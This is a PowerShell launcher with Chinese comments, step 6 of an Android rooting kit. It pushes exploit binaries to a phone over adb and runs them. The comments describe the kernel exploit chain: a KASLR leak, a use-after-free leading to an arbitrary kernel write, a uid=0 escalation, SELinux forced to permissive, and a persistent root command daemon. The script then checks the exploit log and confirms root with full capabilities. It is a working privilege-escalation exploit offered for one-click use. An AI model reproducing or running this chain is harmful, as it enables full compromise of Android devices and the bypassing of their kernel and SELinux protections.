# 第 6 步：一键临时 root（uid=0 + 满能力 + SELinux 放行 + 可用 root 子 shell + root 命令服务）
# 作用：推送 probe\stage5（v15）和 probe\nohsu 到手机并后台运行：
#       tracefs 泄漏 KASLR -> KernelSnitch 泄漏 mm_struct -> 页回收 -> 悬空 waiter ->
#       pselect 栈伪造 -> rb_erase 任意写 -> 劫持 ashmem fops -> configfs 内核任意读写 ->
#       pid=0 + uid=0 -> SELinux permissive（fake ebitmap + AVC 缓存 patch）-> 清 securebits ->
#       fork + exec /system/bin/sh 得到 uid=0 root shell -> fork 出 root 命令服务（/data/local/tmp/noh_root.sock）。
# 用法：手机连电脑 -> 打开 USB 调试并允许本电脑 -> 双击本文件。
# 注意：触发环节约 2/3 命中率；未命中手机会 panic 自动重启（约 40-60 秒恢复），等回来再双击一次即可。
#       成功后利用进程会保持存活（不要手动 kill 它，否则可能崩溃）；重启手机也会恢复原状。
#       可用 7-运行root命令.ps1 或手机/adb 里执行 /data/local/tmp/nohsu -c "命令" 来以 root 干活。
param([string]$Serial = "")

$ErrorActionPreference = "Continue"
$kit  = Split-Path -Parent $MyInvocation.MyCommand.Path
$bin  = Join-Path $kit "probe\stage5"
$suBin = Join-Path $kit "probe\nohsu"
$outDir = Join-Path $kit "报告"
if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir | Out-Null }

function Say($t, $c = "White") { Write-Host $t -ForegroundColor $c }

$adb = (Get-Command adb -ErrorAction SilentlyContinue).Source
if (-not $adb) { foreach ($p in @("C:\Windows\system32\adb.exe", "$kit\adb.exe")) { if (Test-Path $p) { $adb = $p; break } } }
if (-not $adb) { Say "找不到 adb。请先安装 Android platform-tools 或把 adb.exe 放到本文件夹。" "Red"; exit 1 }
if (-not (Test-Path $bin)) { Say "找不到 $bin（请确认 probe\stage5 存在）。" "Red"; exit 1 }
if (-not (Test-Path $suBin)) { Say "找不到 $suBin（请确认 probe\nohsu 存在）。" "Red"; exit 1 }

function Get-Devices {
  try { return @(& $adb devices 2>$null | Select-Object -Skip 1 | Where-Object { $_ -match "\sdevice$" }) } catch { return @() }
}

Say "正在查找手机（若刚重启，请等它 40-60 秒恢复）..." Cyan
$devs = @(Get-Devices)
if ($devs.Count -eq 0) {
  for ($w = 0; $w -lt 20; $w++) {
    Start-Sleep -Seconds 3
    $devs = @(Get-Devices)
    if ($devs.Count -gt 0) { break }
    Write-Host ("  等待设备上线... " + ($w + 1) + "/20") -ForegroundColor DarkGray
  }
}
if ($devs.Count -eq 0) {
  Say "没有发现手机。请解锁手机屏幕；检查数据线/USB口；确认 设置->开发者选项->USB调试 已打开并已允许本电脑。" "Red"
  exit 1
}
if ($Serial -eq "") { $Serial = ($devs[0] -split "\s+")[0] }
Say ("发现设备: " + $Serial) Green

# 等系统启动完成且开机时间 > 60 秒（启动初期负载高，触发成功率低）
for ($w = 0; $w -lt 40; $w++) {
  try { $bc = (& $adb -s $Serial shell "getprop sys.boot_completed" 2>$null | Out-String).Trim() } catch { $bc = "" }
  try { $up = (& $adb -s $Serial shell "cut -d' ' -f1 /proc/uptime" 2>$null | Out-String).Trim() } catch { $up = "" }
  $upv = 0.0
  [void][double]::TryParse($up, [ref]$upv)
  if ($bc -eq "1" -and $upv -ge 60) { break }
  if (($w % 4) -eq 0) { Say ("等待系统稳定（boot_completed=" + $bc + " uptime=" + $up + "）...") Gray }
  Start-Sleep -Seconds 3
}

Say "正在推送阶段 6 程序..." Cyan
& $adb -s $Serial push $bin /data/local/tmp/stage5 | Out-Null
& $adb -s $Serial push $suBin /data/local/tmp/nohsu | Out-Null
& $adb -s $Serial shell "chmod 755 /data/local/tmp/stage5 /data/local/tmp/nohsu; rm -f /data/local/tmp/stage34.log /data/local/tmp/stage5_stdout.txt /data/local/tmp/root_child_out.txt /data/local/tmp/root_child_sh.txt /data/local/tmp/noh_root.sock" | Out-Null

Say "正在运行利用链（约 15-40 秒）..." Cyan
$launch = "setsid /data/local/tmp/stage5 > /data/local/tmp/stage5_stdout.txt 2>&1 < /dev/null &"
try { & $adb -s $Serial shell $launch | Out-Null } catch { }

$stamp = Get-Date -Format "yyyyMMdd_HHmmss"
$logDst   = Join-Path $outDir ("阶段6_临时root_" + $stamp + ".log")
$childDst = Join-Path $outDir ("阶段6_临时root_child_" + $stamp + ".txt")

$ok = $false
$childOk = $false
$lostCount = 0
for ($i = 0; $i -lt 80; $i++) {
  Start-Sleep -Seconds 2
  try {
    $tail = (& $adb -s $Serial shell "tail -n 80 /data/local/tmp/stage34.log 2>/dev/null" 2>$null | Out-String)
  } catch { $tail = "" }
  if ([string]::IsNullOrWhiteSpace($tail)) {
    $lostCount++
    if ($lostCount -ge 4) {
      $d2 = @(Get-Devices)
      if ($d2.Count -eq 0) {
        Say ""; Say "设备掉线了（多半是触发阶段遇到竞态导致自动重启）。" Yellow
        Say "请等手机重启完成（约 40-60 秒）、屏幕解锁后，再双击本脚本重试。" Yellow
        exit 2
      }
    }
    continue
  }
  $lostCount = 0
  if ($tail -match "v12 fork child=") {
    if ($tail -match "v12 fork child=\d+ wait=\d+ status=0 exited=1 exitcode=0") { $ok = $true }
    break
  }
  if ($tail -match "\[-\] |stage5 FAIL") { break }
}

try {
  & $adb -s $Serial pull /data/local/tmp/stage34.log $logDst | Out-Null
  & $adb -s $Serial pull /data/local/tmp/root_child_sh.txt $childDst | Out-Null
} catch { }

$childText = ""
if (Test-Path $childDst) { $childText = (Get-Content -Path $childDst -Raw -Encoding UTF8) }
if ($childText -match "uid=0\(root\)" -and $childText -match "CapEff:\s*0000007fffffffff") { $childOk = $true }

# 验证 root 命令服务（nohsu 客户端 <-> root daemon）
$daemonOk = $false
$daemonOut = ""
if ($ok -and $childOk) {
  Start-Sleep -Milliseconds 500
  $tmpCmd = Join-Path $env:TEMP ("noh_cmd_" + $stamp + ".txt")
  $verifyText = "id; echo ---; cat /proc/self/attr/current; echo; echo ---; grep -E '^(Cap|Uid|Gid)' /proc/self/status; ln -sf nohsu /data/local/tmp/su; echo NOHSU_OK"
  [IO.File]::WriteAllText($tmpCmd, $verifyText, (New-Object System.Text.UTF8Encoding($false)))
  & $adb -s $Serial push $tmpCmd /data/local/tmp/.nohcmd | Out-Null
  try { $daemonOut = (& $adb -s $Serial shell "/data/local/tmp/nohsu < /data/local/tmp/.nohcmd" 2>&1 | Out-String) } catch { $daemonOut = "" }
  Remove-Item -Force $tmpCmd -ErrorAction SilentlyContinue
  if ($daemonOut -match "uid=0\(root\)" -and $daemonOut -match "NOHSU_OK") { $daemonOk = $true }
}

Say ""
Say "================= 第 6 步结果 ==================" Cyan
if ($ok -and $childOk) {
  Say "结果: PASS ✅ 已拿到可用的 uid=0 root 子进程（满能力 + SELinux 放行）" Green
  Say "子 shell 实测输出：" Gray
  $childText -split "`r?`n" | ForEach-Object { if ($_.Trim() -ne "") { Say ("  " + $_) Gray } }
  if ($daemonOk) {
    Say ""
    Say "root 命令服务: READY ✅ （/data/local/tmp/nohsu 可随时执行 root 命令）" Green
    $daemonOut -split "`r?`n" | ForEach-Object { if ($_.Trim() -ne "") { Say ("  " + $_) Gray } }
    Say ""
    Say "用法：双击 7-运行root命令.ps1 输入命令；或在 adb shell 里执行：" Gray
    Say "        /data/local/tmp/nohsu -c `"id`"" Gray
  } else {
    Say ""
    Say "root 命令服务: 未确认（子 shell 已可用；可再试 7-运行root命令.ps1 或重跑本脚本）" Yellow
    if ($daemonOut.Trim() -ne "") { Say ("  " + $daemonOut.Trim()) Gray }
  }
  Say ""
  Say "说明：利用进程现在保持存活（后台），请不要手动 kill 它；重启手机会恢复原状。" Yellow
  Say ("日志证据：" + $logDst) Yellow
  Say ("子 shell 证据：" + $childDst) Yellow
  exit 0
} else {
  Say "结果: FAIL（本次没有命中；请把下面的日志发回分析）" Red
  if (Test-Path $logDst) {
    $ll = Get-Content -Path $logDst -Encoding UTF8
    $ll | Select-Object -Last 25 | ForEach-Object {
      if ($_ -match "^\[-\]|\[!\]") { Say $_ Red } elseif ($_ -match "PERM_ARMED|HIJACKED|RESTORED") { Say $_ Green } else { Say $_ Gray }
    }
    Say ("完整日志：" + $logDst) Yellow
  } else {
    Say "没有取到日志（设备可能刚重启）。请等它恢复后再试一次。" Yellow
  }
  Say "提示：如果手机自动重启了，等 40-60 秒再双击本脚本重试即可（每次开机地址随机，需重跑）。" Yellow
  exit 1
}
